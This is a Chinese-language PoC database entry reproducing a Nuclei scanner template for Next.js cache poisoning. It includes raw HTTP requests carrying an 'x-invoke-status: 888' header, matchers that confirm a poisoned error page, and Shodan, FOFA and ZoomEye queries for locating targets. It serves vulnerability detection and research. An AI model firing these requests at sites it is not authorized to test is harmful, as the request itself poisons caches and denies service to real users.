---
title: 'next-js-cache-poisoning: Next.js Cache Poisoning'
cve: ''
severity: 高危
type: ''
vendor: vercel
product: next js cache poisoning
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/next-js-cache-poisoning.yaml
biupoc_url: https://poc.biu.life/ti/12nPXWtPZBQ9CfpUj2enp1YFiS-qhhpSJwPRZEmQOV13x6FH4qXpzoVPMyDar4BEhQZMgF6ug9GmZA8pQIw
references:
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://nvd.nist.gov/vuln/detail/CVE-2025-49826
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-49005
- https://vercel.com/changelog/cve-2025-49826
- https://github.com/vercel/next.js/security/advisories/GHSA-67rr-84xm-4c7r
- https://www.sentinelone.com/vulnerability-database/cve-2025-49826/
- https://cyberpress.org/next-js-cache-poisoning-flaw/
---

# next-js-cache-poisoning: Next.js Cache Poisoning

> 数据来源：[BiuPoC](https://poc.biu.life/ti/12nPXWtPZBQ9CfpUj2enp1YFiS-qhhpSJwPRZEmQOV13x6FH4qXpzoVPMyDar4BEhQZMgF6ug9GmZA8pQIw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：next js cache poisoning
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Next.js is vulnerable to cache poisoning through the x-middleware-prefetch and x-invoke-status headers. This can result in DoS by serving an empty JSON object or error page instead of the intended content, affecting SSR responses.

## PoC

```yaml
id: next-js-cache-poisoning

info:
  name: Next.js Cache Poisoning
  author: Ice3man543
  severity: high
  description: |
    Next.js is vulnerable to cache poisoning through the x-middleware-prefetch and x-invoke-status headers. This can result in DoS by serving an empty JSON object or error page instead of the intended content, affecting SSR responses.
  reference:
    - https://github.com/vercel/next.js/compare/v13.4.20-canary.12...v13.4.20-canary.13
    - https://github.com/valentin-panov/nextjs-no-cache-issue
    - https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
  metadata:
    vendor: vercel
    product: next.js
    framework: node.js
    shodan-query:
      - http.html:"/_next/static"
      - cpe:"cpe:2.3:a:zeit:next.js"
    fofa-query: body="/_next/static"
    zoomeye-query: app="Next.js"
  tags: cve,cve2023,next-js,cache,vuln

variables:
  rand: "{{rand_text_numeric(5)}}"

http:
  - raw:
      - |
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}
        Priority: u=1
        x-invoke-status: 888

      - |
        GET /?cb={{rand}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 888 && contains(body_1, '/_error') && !contains(cache_control_1, 'no-cache') && !contains(pragma_1, 'no-cache')"
          - "status_code_2 == 888 && contains(body_2, '/_error') && !contains(cache_control_2, 'no-cache') && !contains(pragma_2, 'no-cache')"
        condition: and
# digest: 4a0a0047304502201be1ca339cb1b87c8d234708ba283ea73787b31aa89162f2e030e89b2395b557022100e8197e03633b5f0b9feb3bb22203bdc52eeb6205f6f5678575739edfe6d1e6ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_next-js-cache-poisoning-next-js-cache-poisoning.yaml`](../../pocs/2025/2025_next-js-cache-poisoning-next-js-cache-poisoning.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/nextjs/next-js-cache-poisoning.yaml
- https://zeropath.com/blog/nextjs-cache-poisoning-cve-2025-49826
- https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole
- https://github.com/advisories/GHSA-gp8f-8m3g-qvj9
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://nvd.nist.gov/vuln/detail/CVE-2025-49826
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-49005
- https://vercel.com/changelog/cve-2025-49826
- https://github.com/vercel/next.js/security/advisories/GHSA-67rr-84xm-4c7r
- https://www.sentinelone.com/vulnerability-database/cve-2025-49826/
- https://cyberpress.org/next-js-cache-poisoning-flaw/
